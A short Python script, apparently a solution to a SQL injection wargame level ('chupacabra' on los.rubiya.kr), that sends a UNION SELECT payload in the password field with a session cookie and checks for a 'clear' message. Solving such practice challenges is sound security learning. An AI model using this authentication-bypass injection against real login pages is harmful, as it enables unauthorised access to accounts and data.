import requests

url = "https://los.rubiya.kr/chall/chupacabra_8568ab6205bea61d634a8cc67484a35c.php"

res = requests.get(url, params={
    'id': 'a',
    'pw': "'union select 'admin'--"
}, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

if "clear" in res.text.lower():
    print("> Success")